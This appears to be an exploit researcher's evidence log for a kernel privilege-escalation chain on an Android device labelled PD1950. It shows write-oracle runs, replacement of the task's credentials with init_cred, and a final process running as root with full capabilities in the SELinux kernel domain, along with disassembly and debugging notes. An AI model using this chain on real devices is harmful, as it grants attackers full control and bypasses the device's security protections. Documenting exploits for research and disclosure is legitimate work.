# Real-device evidence

All logs below were observed on the PD1950 target described in the README.
They are excerpts; repeated boots can produce different PIDs, slides and stack
addresses.

## 1. Write oracle: zero write

Mode: `zerocomm` (`g_probe=35`)

```text
slide=0x2507200000 text=0xffffffa50f280000
W stack base=0xffffff8033208000
fake_lock=0xffffff803320bc80

W returned ret=0
T2 left M2 wait, ret=-110
W stamped waiter, setsockopt ret=-99

post-trigger uid=2000 euid=2000 gid=2000 hb_started=1 hb_ret=0 hb_done=0
[+] comm= hex=0000000000000000
rc=3
```

`prctl(16 /* PR_GET_NAME */, ...)` read eight zero bytes after the stage.
The earlier false observation of zero comm was caused by using option 15
(`PR_SET_NAME`) while reading; this run uses the corrected option 16.

## 2. Write oracle: nonzero pointer write

Mode: `writetest` (`g_probe=39`)

```text
pc=0xffffff8027e13c60        // writable pointer V in stamped W stack
target=0xfffffffa6a52b4a0    // main->comm
fake_lock=0xffffff8027e13c80

[+] comm=`<
 hex=603ce12780ffffff
rc=3
```

`60 3c e1 27 80 ff ff ff` little-endian is `0xffffff8027e13c60`, exactly V.
This confirms `*(target)=value` on PD1950.

## 3. `init_cred` as write value / collateral target

Mode: `initptr` (`g_probe=40`)

```text
pc=init_cred
target=main->comm

[+] comm=0m
 hex=306da3fea6ffffff
post-trigger uid=2000 euid=2000 ...
rc=3
```

The comm bytes are the little-endian `init_cred` pointer; the process survived
the collateral store at `init_cred+8`.

## 4. Stage 1: `real_cred`

Mode: `fullroot` (`g_probe=45`), stage 1:

```text
run_stage(g_text + OFF_INIT_CRED, g_cur + TASK_REAL_CRED)
```

Marks:

```text
leak-start
fullroot-start
pre-trigger
post-go
cal-ret=-110
fullroot-real-done
```

External `/proc/<pid>/status` after stage 1:

```text
Uid:    0   0   4294967256  0
CapEff: 0000003fffffffff
/proc/<pid>/attr/current = u:r:kernel:s0
```

At that point the process still reported `getuid=2000/euid=2000` because only
`real_cred` had been replaced.

## 5. Final successful process

Mode: `fullroot`, two stages with retries for the second stage.

External proof from PID 11037 on the successful boot:

```text
# cat /proc/11037/comm
R0_0

# cat /proc/11037/status
Name:   R0_0
Umask:  0000
State:  S (sleeping)
Tgid:   11037
Ngid:   0
Pid:    11037
PPid:   1
TracerPid: 0
Uid:    0   0   4294967279  0
Gid:    3884433944  0   0   0
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000

# cat /proc/11037/attr/current
u:r:kernel:s0

# ps -T -p 11037
root  11037 11037 ... S R0_0
```

The executable set its own thread name only after:

```c
long u = syscall(SYS_getuid);
long e = syscall(SYS_geteuid);
snprintf(nm, sizeof(nm), "R%ld_%ld", u, e);
syscall(__NR_prctl, 15 /* PR_SET_NAME */, nm);
```

Therefore `comm=R0_0` is direct in-process evidence that both syscalls returned
zero. The process then entered `pause()` and remained alive for external
inspection.

The abnormal Gid / saved-uid fields are the documented collateral-write effect
on `init_cred+8`; real/effective/fs uid are zero and capabilities are intact.

## 6. HB diagnostic evidence used to find the final bugs

### 6.1 Stuck retry loop with the original lock

When the low-stack fake lock was not actually zero (or stamp was overwritten),
HB's per-task perf showed:

```text
[hbpf] ip=_raw_spin_unlock_irq+0x10   LR=rt_mutex_adjust_prio_chain+0x238
[hbpf-regs] x21=original rt_mutex      x25=W=stack_base+0x3ce0
```

The loop at `rt_mutex_adjust_prio_chain`:

```text
10a074 mov x0,x21
10a078 bl  __lock_text_start        ; qspin trylock(fake_lock.wait_lock)
10a07c cbnz w0,10a0a0
10a084 bl  _raw_spin_unlock_irq     ; release W->pi_lock
10a090 bl  _raw_spin_lock_irq       ; retry
10a094 ldr x25,[x19,#0x8a8]         ; reload W->pi_blocked_on
10a098 cbnz x25,10a028
```

### 6.2 After stamp persistence and fresh zero fake lock

```text
x25 = ffffff802889bce0 = stack_base+0x3ce0  (W)
x21 = ffffff802889bc80 = stack_base+0x3c80  (fake rt_mutex)
```

This confirmed both the forged waiter address and the fake lock address read
by the kernel. The subsequent `zerocomm`, `writetest`, `initptr`, `spinreal`,
and `fullroot` runs all used this corrected configuration.

## 7. Why a successful process has no ordinary stdout proof

After the second stage, main has `u:r:kernel:s0`. The kernel-domain SELinux
policy denies writes to `/data/local/tmp/gl12.out` and `/data/local/tmp/gl12.log`.
Consequently the final `printf`/mark cannot be relied on; the external
`/proc/<pid>/comm == R0_0` proof is intentionally written through `prctl` so it
survives the credential transition without any file write.
